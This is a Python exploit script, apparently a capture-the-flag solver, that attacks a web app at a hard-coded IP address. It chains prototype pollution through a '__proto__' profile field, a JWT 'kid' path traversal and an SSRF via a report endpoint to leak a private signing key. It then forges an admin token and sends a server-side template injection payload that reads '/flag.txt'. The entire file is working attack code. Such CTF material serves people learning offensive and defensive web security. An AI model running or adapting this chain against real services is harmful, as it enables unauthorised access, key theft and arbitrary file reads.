#!/usr/bin/env python3
import json
import time
import base64
import requests
import jwt

BASE = "http://178.128.24.96:126"
S = requests.Session()


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


user = "solver_user"
password = "solver_pass_123"

print("[+] register")
S.post(f"{BASE}/api/register", json={"username": user, "password": password}, timeout=10)

print("[+] login")
r = S.post(f"{BASE}/api/login", json={"username": user, "password": password}, timeout=10)
r.raise_for_status()
token = r.json()["token"]
S.headers.update({"Authorization": f"Bearer {token}"})

print("[+] set polluted theme")
r = S.patch(
    f"{BASE}/api/profile/theme",
    json={"theme": {"__proto__": {"isInternal": True}}},
    timeout=10,
)
r.raise_for_status()

header = {"alg": "RS256", "typ": "JWT", "kid": "../../keys/private/admin.pem"}
payload = {"sub": "123", "role": "user", "iat": int(time.time())}
fake_token = f"{b64url(json.dumps(header).encode())}.{b64url(json.dumps(payload).encode())}.x"

url = f"http://notes.ramadhanctf.local@app:3000/internal/debug/jwk?token={fake_token}"

print("[+] submit report")
r = S.post(f"{BASE}/api/report", json={"url": url}, timeout=10)
r.raise_for_status()
report_id = r.json()["id"]

print("[+] wait report processing")
result = None
for _ in range(30):
    time.sleep(1)
    rr = S.get(f"{BASE}/api/report/{report_id}", timeout=10)
    rr.raise_for_status()
    data = rr.json()
    if data["status"] in ("processed", "failed"):
      result = data["result"]
      break

if not result or "BEGIN PRIVATE KEY" not in result:
    raise SystemExit("[-] failed to leak private key")

private_key = result
print("[+] private key leaked")

admin_token = jwt.encode(
    {"sub": 1, "username": "admin", "role": "admin", "iss": "qiyam-ledger"},
    private_key,
    algorithm="RS256",
    headers={"kid": "admin.pem"},
)

payload = "<%=global.process.mainModule.require('fs').readFileSync('/flag.txt','utf8')%>"
headers = {"Authorization": f"Bearer {admin_token}"}

print("[+] trigger ssti")
r = S.get(f"{BASE}/admin/export", params={"tpl": payload}, headers=headers, timeout=10)
r.raise_for_status()
print(r.text.strip())
